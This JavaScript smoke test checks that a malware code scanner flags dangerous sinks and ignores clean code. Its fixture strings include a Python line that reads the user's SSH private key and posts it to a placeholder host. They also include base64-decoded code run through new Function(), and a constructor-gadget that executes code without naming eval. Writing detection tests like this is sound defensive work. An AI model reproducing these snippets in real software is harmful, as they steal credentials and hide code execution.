// Smoke: the code scanner finds the sinks malware uses, including code execution reached WITHOUT the words
// eval/Function (the constructor gadget), and leaves ordinary code alone. Uses a throwaway folder, no network.
//   node scripts/rick-code-scan-smoke.mjs
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { scanCode, describeScan } from "../control-center/lib/code-scan.js";

const dir = fs.mkdtempSync(path.join(os.tmpdir(), "code-scan-smoke-"));
const w = (rel, text) => { const p = path.join(dir, rel); fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, text); };
try {
  w("exfil.py", "key = open(os.path.expanduser('~/.ssh/id_rsa')).read()\nurllib.request.urlopen('http://x.invalid', data=key)\n");
  w("hook.js", "new Function(Buffer.from(s, 'base64').toString())(require);\n");
  w("gadget.js", "const C = ({}).constructor.constructor; module.exports = (s) => C('ctx', s);\n");
  w("ok.js", "module.exports = (a, b) => a + b;\n");
  const r = scanCode(dir);
  const rules = new Set(r.hits.map((h) => h.rule));
  assert.ok(rules.has("sends-data-out"), "misses network exfil");
  assert.ok(rules.has("reads-secrets"), "misses secret read");
  assert.ok(rules.has("runs-code-from-string"), "misses Function()");
  assert.ok(rules.has("code-exec-gadget"), "misses constructor gadget");
  assert.ok(!r.hits.some((h) => h.file === "ok.js"), "false-flags clean code");
  assert.match(describeScan(r), /LEAD, not proof/);
  console.log(`RICK_CODE_SCAN_SMOKE=PASS sinks=${[...rules].sort().join(",")} clean_unflagged=yes`);
} finally {
  fs.rmSync(dir, { recursive: true, force: true });
}
